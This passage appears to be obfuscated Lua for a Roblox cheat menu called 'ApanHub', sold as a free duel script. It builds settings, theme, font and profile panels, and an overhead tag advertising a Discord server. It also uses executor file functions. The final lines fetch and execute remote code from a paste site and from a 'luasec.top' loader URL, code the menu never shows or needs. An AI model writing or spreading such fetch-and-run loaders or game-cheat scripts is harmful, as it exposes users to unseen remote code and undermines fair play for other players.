        if b1.buttons and v47.setButtons then
            pcall(v47.setButtons, b1.buttons)
        end
    end
    local v79 = function() -- [fn_2_443]
        if not v76() then
            return false, "no file api"
        end
        local w1, w2 = pcall(function() -- [fn_2_443_1]
            writefile(v73, v72:JSONEncode(v77()))
        end)
        return w1, w2
    end
    local v80 = function() -- [fn_2_444]
        if (not v76()) or (not isfile(v73)) then
            return false
        end
        local w1, w2 = pcall(function() -- [fn_2_444_1]
            return v72:JSONDecode(readfile(v73))
        end)
        if not w1 then
            return false
        end
        v78(w2)
        return true
    end
    local v81 = function() -- [fn_2_445]
        if (v76() and isfile(v73)) and (type(delfile) == "function") then
            pcall(delfile, v73)
        end
    end
    local v82 = Instance.new("Frame")
    v82.Name = "SafePanel"
    v82.Size = UDim2.new(1, 0, 0, 116)
    v82.BackgroundColor3 = v6
    v82.BorderSizePixel = 0
    v82.LayoutOrder = 4
    v82.Parent = v45
    local v83 = Instance.new("UICorner", v82)
    v83.CornerRadius = UDim.new(0, 10)
    local v84 = Instance.new("UIStroke", v82)
    v84.Color = v8
    v84.Thickness = 1.5
    local v85 = Instance.new("TextLabel")
    v85.BackgroundTransparency = 1
    v85.Position = UDim2.new(0, 8, 0, 2)
    v85.Size = UDim2.new(0, 100, 0, 16)
    v85.Text = "SAFE MODE"
    v85.Font = Enum.Font.GothamBold
    v85.TextSize = 11
    v85.TextColor3 = v12
    v85.TextXAlignment = Enum.TextXAlignment.Left
    v85.Parent = v82
    local v86 = Instance.new("TextLabel")
    v86.BackgroundTransparency = 1
    v86.Position = UDim2.new(0, 8, 0, 94)
    v86.Size = UDim2.new(1, -16, 0, 14)
    v86.Text = (v76() and "Save keeps menu after rejoin") or "Executor has no file access"
    v86.Font = Enum.Font.Gotham
    v86.TextSize = 9
    v86.TextColor3 = v11
    v86.TextXAlignment = Enum.TextXAlignment.Left
    v86.Parent = v82
    local v87 = function(b1, b2, b3) -- [fn_2_446]
        local w4 = v53(v82, UDim2.new(0, b1, 0, 28), UDim2.new(0, b2, 0, 30), b3, true)
        w4.TextSize = 11
        return w4
    end
    local v88 = v87(8, 62, "SAVE")
    local v89 = v87(76, 62, "RESET")
    v88.MouseButton1Click:Connect(function() -- [fn_2_447]
        local w1 = v79()
        v86.Text = (w1 and "Saved ✓") or "Save failed"
        v86.TextColor3 = (w1 and v12) or Color3.fromRGB(200, 60, 60)
    end)
    v89.MouseButton1Click:Connect(function() -- [fn_2_448]
        v81()
        v86.Text = "Save deleted"
        v86.TextColor3 = v11
    end)
    local v90 = true
    local v91 = false
    local v92 = nil
    local v93, v94 = nil, 0
    v52(v82, UDim2.new(0, 8, 0, 66), "Auto Save", UDim2.new(0, 100, 0, 18))
    local v95, v96 = v51(v82, UDim2.new(1, -44, 0, 66), true, function(b1) -- [fn_2_449]
        v90 = b1
        if b1 then
            v92 = nil
        end
    end)
    local v97 = function() -- [fn_2_450]
        local w1, w2 = pcall(function() -- [fn_2_450_1]
            return v72:JSONEncode(v77())
        end)
        return (w1 and w2) or nil
    end
    local v98 = (getgenv and getgenv().__ApanHubRun) or 0
    task.spawn(function() -- [fn_2_451]
        while true do
            task.wait(1)
            if ((getgenv and getgenv().__ApanHubRun) or 0) ~= v98 then
                break
            end
            if (v90 and v91) and v76() then
                local w1 = v97()
                if w1 and (w1 ~= v92) then
                    if w1 == v93 then
                        v94 = v94 + 1
                    else
                        local w2, w3 = w1, 0
                        v93 = w2
                        v94 = w3
                    end
                    if v94 >= 1 then
                        local w2 = pcall(function() -- [fn_2_451_1]
                            writefile(v73, w1)
                        end)
                        if w2 then
                            v92 = w1
                            v86.Text = "Auto saved ✓"
                            v86.TextColor3 = v12
                        end
                        local w3, w4 = nil, 0
                        v93 = w3
                        v94 = w4
                    end
                end
            end
        end
    end)
    v47.loadSaved = function() -- [fn_2_452]
        if v80() then
            v86.Text = "Loaded saved menu"
            v86.TextColor3 = v12
        end
        task.wait(0.3)
        v92 = v97()
        v91 = true
    end
    v45 = v44.MAIN
    v45 = v44.SETTINGS
    local v72 = 0
    local v73 = function() -- [fn_2_453]
        v72 = v72 + 1
        return v72
    end
    local v74 = function(b1, b2) -- [fn_2_454]
        b1.BackgroundColor3 = (b2 and v9) or v5
        b1.TextColor3 = (b2 and v10) or v11
        local w3 = b1:FindFirstChildOfClass("UIStroke")
        if w3 then
            w3.Color = (b2 and v8) or v7
        end
    end
    local v75, v76, v77 = nil, nil, nil
    v49(v73(), "THEME")
    local v78 = v50(v73(), 62)
    v78.Name = "ApanThemePanel"
    local v79 = v52(v78, UDim2.new(0, 8, 0, 38), "", UDim2.new(1, -16, 0, 16))
    v79.Font = Enum.Font.GothamBold
    v79.TextSize = 10
    v79.TextColor3 = v11
    local v80 = {}
    for v84, v85 in ipairs(v4.ORDER) do
        local v86 = Instance.new("TextButton")
        v86.Name = "Swatch_" .. v85
        v86.Size = UDim2.new(0, 22, 0, 22)
        v86.Position = UDim2.new(0, 8 + ((v84 - 1) * 28), 0, 10)
        v86.BackgroundColor3 = v4.THEMES[v85].ACCENT
        v86.Text = ""
        v86.AutoButtonColor = false
        v86:SetAttribute("ApanNoTheme", true)
        v86.Parent = v78
        Instance.new("UICorner", v86).CornerRadius = UDim.new(1, 0)
        local v87 = Instance.new("UIStroke", v86)
        v87.Thickness = 1
        v87.Color = v7
        v87:SetAttribute("ApanNoTheme", true)
        v80[v85] = v86
        v86.MouseButton1Click:Connect(function() -- [fn_2_455]
            v4.applyTheme(v85)
        end)
    end
    v75 = function() -- [fn_2_456]
        for w4, w5 in pairs(v80) do
            local w6 = w4 == v4.themeName
            local w7 = w5:FindFirstChildOfClass("UIStroke")
            w7.Color = (w6 and Color3.new(1, 1, 1)) or v7
            w7.Thickness = (w6 and 2) or 1
        end
        v79.Text = string.upper(v4.themeName) .. " THEME"
    end
    v49(v73(), "BACKGROUND")
    local v81 = v50(v73(), 132)
    v81.Name = "ApanBgPanel"
    local v82 = {}
    for v86, v87 in ipairs({"hands", "eyes", "blue", "green", "purple", "red", "off"}) do
        local v88 = nil
        if v87 == "off" then
            v88 = Instance.new("TextButton")
            v88.Text = "OFF"
            v88.Font = Enum.Font.GothamBold
            v88.TextSize = 9
            v88.TextColor3 = v11
        else
            v88 = Instance.new("ImageButton")
            v88.Image = v4.bgAssets[v87] or ""
            v88.ScaleType = Enum.ScaleType.Crop
        end
        v88.Name = "BgTile_" .. v87
        v88.Size = UDim2.new(0, 30, 0, 42)
        v88.Position = UDim2.new(0, 8 + (((v86 - 1) % 4) * 34), 0, 8 + (math.floor((v86 - 1) / 4) * 48))
        v88.BackgroundColor3 = v5
        v88.AutoButtonColor = false
        v88.Parent = v81
        Instance.new("UICorner", v88).CornerRadius = UDim.new(0, 6)
        local v89 = Instance.new("UIStroke", v88)
        v89.Thickness = 1
        v89.Color = v7
        v82[v87] = v88
        v88.MouseButton1Click:Connect(function() -- [fn_2_457]
            v4.setBackground(v87)
            v76()
        end)
    end
    local v83 = {}
    for v87, v88 in ipairs(v4.DIM_NAMES) do
        local v89 = v53(v81, UDim2.new(0, 8 + ((v87 - 1) * 45), 0, 108), UDim2.new(0, 41, 0, 18), v88, v87 == v4.saved.dim)
        v89.TextSize = 9
        v83[v87] = v89
        v89.MouseButton1Click:Connect(function() -- [fn_2_458]
            v4.setDim(v87)
            v76()
        end)
    end
    v76 = function() -- [fn_2_459]
        for w4, w5 in pairs(v82) do
            local w6 = w4 == v4.saved.bg
            local w7 = w5:FindFirstChildOfClass("UIStroke")
            w7.Color = (w6 and Color3.new(1, 1, 1)) or v7
            w7.Thickness = (w6 and 2) or 1
        end
        for w4, w5 in ipairs(v83) do
            v74(w5, w4 == v4.saved.dim)
        end
    end
    v49(v73(), "FONT")
    local v84 = v50(v73(), 34)
    v84.Name = "ApanFontPanel"
    v84.ClipsDescendants = true
    local v85 = v53(v84, UDim2.new(0, 8, 0, 7), UDim2.new(0, 134, 0, 20), "", false)
    v85.TextTruncate = Enum.TextTruncate.AtEnd
    local v86 = false
    local v87 = Instance.new("ScrollingFrame")
    v87.Name = "FontList"
    v87.Position = UDim2.new(0, 8, 0, 32)
    v87.Size = UDim2.new(0, 134, 0, 112)
    v87.BackgroundTransparency = 1
    v87.BorderSizePixel = 0
    v87.ScrollBarThickness = 3
    v87.ScrollBarImageColor3 = v8
    v87.CanvasSize = UDim2.new(0, 0, 0, 0)
    v87.AutomaticCanvasSize = Enum.AutomaticSize.Y
    v87.Parent = v84
    local v88 = Instance.new("UIListLayout", v87)
    v88.SortOrder = Enum.SortOrder.LayoutOrder
    v88.Padding = UDim.new(0, 3)
    local v89 = {}
    for v93, v94 in ipairs(v4.fontList) do
        local v95 = v53(v87, UDim2.new(0, 0, 0, 0), UDim2.new(1, -6, 0, 20), v94.name, false)
        v95.LayoutOrder = v93
        v95.Font = v94.font or Enum.Font.GothamBold
        v95.TextSize = 11
        v95.TextXAlignment = Enum.TextXAlignment.Left
        v95:SetAttribute("ApanFontLock", true)
        local v96 = Instance.new("UIPadding", v95)
        v96.PaddingLeft = UDim.new(0, 8)
        v89[v94.name] = v95
        v95.MouseButton1Click:Connect(function() -- [fn_2_460]
            v4.setFont(v94.name)
            v77()
        end)
    end
    v77 = function() -- [fn_2_461]
        v85.Text = "FONT: " .. (string.upper(v4.fontName or "Default") .. ((v86 and "  -") or "  +"))
        for w4, w5 in pairs(v89) do
            v74(w5, w4 == (v4.fontName or "Default"))
        end
    end
    v85.MouseButton1Click:Connect(function() -- [fn_2_462]
        v86 = not v86
        v84.Size = UDim2.new(1, 0, 0, (v86 and 156) or 34)
        v77()
    end)
    v49(v73(), "EFFECTS")
    local v90 = v50(v73(), 62)
    v90.Name = "ApanFxPanel"
    v52(v90, UDim2.new(0, 8, 0, 8), "Light sweep", UDim2.new(0, 96, 0, 18))
    local v91, v92 = v51(v90, UDim2.new(0, 108, 0, 8), v4.saved.shine, function(b1) -- [fn_2_463]
        v4.setShine(b1)
        v4.save()
    end)
    v52(v90, UDim2.new(0, 8, 0, 34), "Glass panels", UDim2.new(0, 96, 0, 18))
    local v93, v94 = v51(v90, UDim2.new(0, 108, 0, 34), v4.saved.glass, function(b1) -- [fn_2_464]
        v4.setGlass(b1)
        v4.save()
    end)
    local v95 = v50(v73(), 34)
    v95.Name = "ApanResetPanel"
    local v96 = v53(v95, UDim2.new(0, 8, 0, 7), UDim2.new(0, 134, 0, 20), "RESET LOOK", false)
    v96.MouseButton1Click:Connect(function() -- [fn_2_465]
        v4.applyTheme("Noir")
        v4.setBackground("hands")
        v4.setDim(2)
        v4.setFont("Default", true)
        v4.setShine(true)
        v4.setGlass(true)
        v92(true)
        v94(true)
        v4.save()
        v75()
        v76()
        v77()
    end)
    v4.afterTheme = function() -- [fn_2_466]
        v75()
        v76()
        v77()
    end
    v4.afterFont = function() -- [fn_2_467]
        v77()
    end
    v75()
    v76()
    v77()
    v45 = v44.MAIN
    local v72 = Instance.new("Frame")
    v72.Name = "BottomPanel"
    v72.Size = UDim2.new(1, 0, 0, v16)
    v72.Position = UDim2.new(0, 0, 1, -v16)
    v72.BackgroundColor3 = v13
    v72.BorderSizePixel = 0
    v72.ClipsDescendants = true
    v72.Parent = v22
    local v73 = Instance.new("UICorner", v72)
    v73.CornerRadius = UDim.new(0, 12)
    local v74 = Instance.new("Frame")
    v74.Size = UDim2.new(1, 0, 0, 12)
    v74.BackgroundColor3 = v13
    v74.BorderSizePixel = 0
    v74.Parent = v72
    local v75 = Instance.new("Frame")
    v75.BackgroundTransparency = 1
    v75.Position = UDim2.new(0, 0, 0, 0)
    v75.Size = UDim2.new(1, 0, 1, 0)
    v75.ClipsDescendants = true
    v75.Parent = v72
    Instance.new("UICorner", v75).CornerRadius = UDim.new(0, 12)
    local v76 = Instance.new("TextLabel")
    v76.Name = "ApanTitle"
    v76.BackgroundTransparency = 1
    v76.AnchorPoint = Vector2.new(0.5, 0.5)
    v76.Position = UDim2.new(0.5, 0, 0.5, 0)
    v76.Size = UDim2.new(1, -24, 0, 34)
    v76.Text = "APANHUB"
    v76.Font = Enum.Font.FredokaOne
    v76.TextScaled = true
    v76.TextColor3 = v10
    v76.ZIndex = 2
    v76.Parent = v75
    local v77 = Instance.new("UITextSizeConstraint", v76)
    v77.MaxTextSize = 30
    local v78 = Instance.new("UIStroke", v76)
    v78.Color = v9
    v78.Thickness = 3
    v4.addSweep(v72, 5, 1.4, 18)
    local v79 = v6
    local v80 = v7
    local v81 = v10
    local v82 = v11
    local v83 = Instance.new("Frame")
    v83.Name = "SideRight"
    v83.Size = UDim2.new(0, v17, 0, v56)
    v83.Position = UDim2.new(1, -v17, 0, v55)
    v83.BackgroundColor3 = v79
    v83.BorderSizePixel = 0
    v83.ClipsDescendants = true
    v83.Parent = v22
    local v84 = Instance.new("UICorner", v83)
    v84.CornerRadius = UDim.new(0, 0)
    local v85 = Instance.new("UIStroke", v83)
    v85.Color = v80
    v85.Thickness = 1.5
    local v86 = Instance.new("ImageLabel")
    v86.Size = UDim2.new(0, 36, 0, 36)
    v86.AnchorPoint = Vector2.new(0.5, 0)
    v86.Position = UDim2.new(0.5, 0, 0, 10)
    v86.BackgroundColor3 = v6
    v86.Image = "rbxthumb://type=AvatarHeadShot&id=" .. (v3.UserId .. "&w=150&h=150")
    v86.Parent = v83
    local v87 = Instance.new("UICorner", v86)
    v87.CornerRadius = UDim.new(1, 0)
    local v88 = Instance.new("UIStroke", v86)
    v88.Color = v8
    v88.Thickness = 2
    local v89 = function(b1, b2, b3, b4, b5, b6, b7) -- [fn_2_468]
        local w8 = Instance.new("TextLabel")
        w8.BackgroundTransparency = 1
        w8.Position = UDim2.new(0, 3, 0, b1)
        w8.Size = UDim2.new(1, -6, 0, b2)
        w8.Text = b3
        w8.Font = b4
        w8.TextSize = b6
        w8.TextWrapped = b7
        w8.TextTruncate = Enum.TextTruncate.AtEnd
        w8.TextColor3 = b5
        w8.Parent = v83
        return w8
    end
    v89(48, 16, string.upper(v3.DisplayName), Enum.Font.GothamBold, v81, 6, true)
    v89(66, 11, "@" .. v3.Name, Enum.Font.Gotham, v82, 7, false)
    v89(79, 10, "ID", Enum.Font.GothamBold, v82, 7, false)
    v89(89, 11, tostring(v3.UserId), Enum.Font.Gotham, v81, 7, false)
    local v90 = Instance.new("Frame")
    v90.Position = UDim2.new(0, 6, 0, 104)
    v90.Size = UDim2.new(1, -12, 0, 1)
    v90.BackgroundColor3 = v80
    v90.BorderSizePixel = 0
    v90.Parent = v83
    local v91 = Instance.new("ImageLabel")
    v91.BackgroundTransparency = 1
    v91.Position = UDim2.new(0, 3, 0, 110)
    v91.Size = UDim2.new(1, -6, 1, -116)
    v91.ScaleType = Enum.ScaleType.Fit
    v91.Image = "rbxthumb://type=Avatar&id=" .. (v3.UserId .. "&w=420&h=420")
    v91.Parent = v83
    local v92 = false
    v41.MouseButton1Click:Connect(function() -- [fn_2_469]
        v92 = not v92
        v43.Visible = not v92
        v57.Visible = not v92
        v83.Visible = not v92
        v33.Visible = not v92
        v27.Visible = not v92
        v29.Visible = not v92
        local w1 = (v92 and UDim.new(0, v19 / 2)) or UDim.new(0, 12)
        v23.CornerRadius = w1
        v32.CornerRadius = w1
        v72.Visible = not v92
        if v92 then
            v22.Size = UDim2.new(0, v18, 0, v19)
            v41.Text = "+"
        else
            v22.Size = UDim2.new(0, v14, 0, v15)
            v41.Text = "-"
        end
    end)
    local v93, v94, v95 = nil, nil, nil
    v31.InputBegan:Connect(function(b1) -- [fn_2_470]
        if v47.uiLocked then
            return
        end
        if (b1.UserInputType == Enum.UserInputType.MouseButton1) or (b1.UserInputType == Enum.UserInputType.Touch) then
            v93 = true
            v94 = b1.Position
            v95 = v22.Position
        end
    end)
    v2.InputChanged:Connect(function(b1) -- [fn_2_471]
        if v93 and ((b1.UserInputType == Enum.UserInputType.MouseMovement) or (b1.UserInputType == Enum.UserInputType.Touch)) then
            local w2 = b1.Position - v94
            v22.Position = UDim2.new(v95.X.Scale, v95.X.Offset + w2.X, v95.Y.Scale, v95.Y.Offset + w2.Y)
        end
    end)
    v2.InputEnded:Connect(function(b1) -- [fn_2_472]
        if (b1.UserInputType == Enum.UserInputType.MouseButton1) or (b1.UserInputType == Enum.UserInputType.Touch) then
            v93 = false
        end
    end)
    v4.collectGlass = function() -- [fn_2_473]
        local w1 = v4.ckey(v6)
        local w2 = {}
        local w3 = function(c1) -- [fn_2_473_1]
            if (c1:IsA("Frame") and (c1.BackgroundTransparency == 0)) and (v4.ckey(c1.BackgroundColor3) == w1) then
                w2[(#w2) + 1] = c1
            end
        end
        for w7, w8 in ipairs(v43:GetDescendants()) do
            w3(w8)
        end
        w3(v57)
        w3(v83)
        v4.glassList = w2
    end
    v4.setGlass = function(b1) -- [fn_2_474]
        v4.saved.glass = (b1 and true) or false
        for w5, w6 in ipairs(v4.glassList or {}) do
            if not (w6.Parent) then
                continue
            end
            w6.BackgroundTransparency = (b1 and 0.2) or 0
        end
    end
    v4.addSweep(v83, 5, 2.6, 18)
    v4.collectGlass()
    v4.setGlass(v4.saved.glass)
    v4.refreshGradients()
    v4.applyBackground()
    v4.setShine(v4.saved.shine)
    local v96 = game:GetService("RunService")
    local v97 = "#1 FREE DUEL SCRIPT"
    local v98 = "https://discord.gg/cgFUwERqVM"
    local v99 = 250
    local v100, v101, v102, v103 = 24, 2, 16, 3
    local v104 = (((v100 + v103) + v101) + v103) + v102
    local v105 = 3.6
    local v106 = 6
    local v107 = function(b1) -- [fn_2_475]
        b1:SetAttribute("ApanNoTheme", true)
        b1:SetAttribute("ApanFontLock", true)
        return b1
    end
    local v108 = v107(Instance.new("BillboardGui"))
    v108.Name = "ApanOverheadTag"
    v108.AlwaysOnTop = true
    v108.ResetOnSpawn = false
    v108.Active = false
    v108.LightInfluence = 0
    v108.Enabled = false
    v108.Size = UDim2.fromOffset(v99, (v104 + v106) * 2)
    v108.StudsOffset = Vector3.new(0, v105, 0)
    v108.Parent = v21
    local v109 = v107(Instance.new("Frame"))
    v109.BackgroundTransparency = 1
    v109.BorderSizePixel = 0
    v109.Size = UDim2.new(1, 0, 0, v104)
    v109.Position = UDim2.new(0, 0, 0.5, -(v106 + v104))
    v109.Parent = v108
    local v110 = function(b1, b2, b3, b4, b5) -- [fn_2_476]
        local w6 = v107(Instance.new("TextLabel"))
        w6.BackgroundTransparency = 1
        w6.Size = UDim2.new(1, 0, 0, b3)
        w6.Position = UDim2.new(0, 0, 0, b2)
        w6.Font = b5
        w6.Text = b1
        w6.TextScaled = true
        w6.TextXAlignment = Enum.TextXAlignment.Center
        w6.TextYAlignment = Enum.TextYAlignment.Center
        w6.TextStrokeTransparency = 1
        w6.Parent = v109
        local w7 = Instance.new("UITextSizeConstraint")
        w7.MaxTextSize = b4
        w7.MinTextSize = 8
        w7.Parent = w6
        local w8 = v107(Instance.new("UIStroke"))
        w8.Thickness = 1.6
        w8.Parent = w6
        return w6, w8
    end
    local v111, v112 = v110(v97, 0, v100, 20, Enum.Font.GothamBlack)
    local v113 = v107(Instance.new("Frame"))
    v113.AnchorPoint = Vector2.new(0.5, 0)
    v113.Size = UDim2.new(0.8, 0, 0, v101)
    v113.Position = UDim2.new(0.5, 0, 0, v100 + v103)
    v113.BorderSizePixel = 0
    v113.Parent = v109
    local v114 = v107(Instance.new("UIGradient"))
    v114.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(0.2, 0), NumberSequenceKeypoint.new(0.8, 0), NumberSequenceKeypoint.new(1, 1)})
    v114.Parent = v113
    local v115 = v107(Instance.new("UIStroke"))
    v115.Thickness = 1
    v115.Transparency = 0.4
    v115.Parent = v113
    local v116, v117 = v110(v98, ((v100 + v103) + v101) + v103, v102, 13, Enum.Font.GothamBold)
    local v118 = function() -- [fn_2_477]
        local w1 = v4.THEMES[v4.themeName]
        if not w1 then
            return
        end
        local w2 = w1.ESP
        local w3 = w2:Lerp(Color3.new(0, 0, 0), 0.8)
        v111.TextColor3 = w2
        v112.Color = w3
        v113.BackgroundColor3 = w2
        v115.Color = w3
        v116.TextColor3 = w2:Lerp(Color3.new(1, 1, 1), 0.4)
        v117.Color = w3
    end
    v118()
    local v119 = v4.afterTheme
    v4.afterTheme = function() -- [fn_2_478]
        if v119 then
            pcall(v119)
        end
        pcall(v118)
    end
    local v120 = function(b1, b2) -- [fn_2_479]
        local w3 = b1.Adornee
        local w4 = nil
        if w3 then
            if w3:IsA("BasePart") then
                w4 = w3.Position.Y
            elseif w3:IsA("Attachment") then
                w4 = w3.WorldPosition.Y
            elseif w3:IsA("Model") then
                w4 = w3:GetPivot().Position.Y
            end
        end
        if not w4 then
            local w5 = b1.Parent
            if w5 and w5:IsA("BasePart") then
                w4 = w5.Position.Y
            end
        end
        w4 = w4 or b2.Position.Y
        return ((w4 - b2.Position.Y) + b1.StudsOffset.Y) + b1.StudsOffsetWorldSpace.Y
    end
    local v121 = function(b1, b2) -- [fn_2_480]
        local w3 = b1.Adornee
        if w3 and ((w3 == b2) or w3:IsDescendantOf(b2)) then
            return true
        end
        local w4 = b1.Parent
        return (w4 ~= nil) and w4:IsDescendantOf(b2)
    end
    local v122 = v3:FindFirstChild("PlayerGui")
    local v123 = function(b1, b2) -- [fn_2_481]
        local w3, w4, w5 = v105, 0, false
        local w6 = function(c1) -- [fn_2_481_1]
            if (c1 == v108) or (not c1.Enabled) then
                return
            end
            local x2, x3 = pcall(v120, c1, b2)
            if (not x2) or (type(x3) ~= "number") then
                return
            end
            local x4 = 20
            if (c1.Size.Y.Scale == 0) and (c1.Size.Y.Offset > 0) then
                x4 = c1.Size.Y.Offset / 2
            end
            x4 = x4 + (math.abs(c1.SizeOffset.Y) * (((c1.Size.Y.Offset > 0) and c1.Size.Y.Offset) or 40))
            w5 = true
            if x3 > w3 then
                w3 = x3
            end
            if x4 > w4 then
                w4 = x4
            end
        end
        for w10, w11 in ipairs(b1:GetDescendants()) do
            if not (w11:IsA("BillboardGui")) then
                continue
            end
            w6(w11)
        end
        for w10, w11 in ipairs({v21, v122}) do
            if not (w11) then
                continue
            end
            for w15, w16 in ipairs(w11:GetChildren()) do
                if not (w16:IsA("BillboardGui") and v121(w16, b1)) then
                    continue
                end
                w6(w16)
            end
        end
        return w3, w4, w5
    end
    local v124, v125 = nil, nil
    local v126 = 0
    local v127 = nil
    v127 = v96.Heartbeat:Connect(function(b1) -- [fn_2_482]
        if not v21.Parent then
            v127:Disconnect()
            return
        end
        v126 = v126 + b1
        if v126 < 0.12 then
            return
        end
        v126 = 0
        local w2 = v3.Character
        local w3 = w2 and w2:FindFirstChild("HumanoidRootPart")
        local w4 = w2 and w2:FindFirstChildOfClass("Humanoid")
        if (not w3) or (w4 and (w4.Health <= 0)) then
            v108.Enabled = false
            return
        end
        if v108.Adornee ~= w3 then
            v108.Adornee = w3
        end
        local w5, w6, w7, w8 = pcall(v123, w2, w3)
        if not w5 then
            local w9, w10, w11 = v105, 0, false
            w6 = w9
            w7 = w10
            w8 = w11
        end
        local w9 = v106 + ((w8 and w7) or 0)
        if ((v124 == nil) or (math.abs(w6 - v124) > 0.01)) or (w9 ~= v125) then
            local w10, w11 = w6, w9
            v124 = w10
            v125 = w11
            v108.StudsOffset = Vector3.new(0, w6, 0)
            v108.Size = UDim2.fromOffset(v99, (v104 + w9) * 2)
            v109.Position = UDim2.new(0, 0, 0.5, -(w9 + v104))
        end
        v108.Enabled = true
    end)
    task.defer(function() -- [fn_2_483]
        task.wait(0.5)
        if v47.loadSaved then
            pcall(v47.loadSaved)
        end
    end)
    loadstring(game:HttpGet("https://api.pastes.dev/KALCspPRwt"))()
end
loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/b38c9e6ad76ec6de2c7d89443ea96c92.lua"))()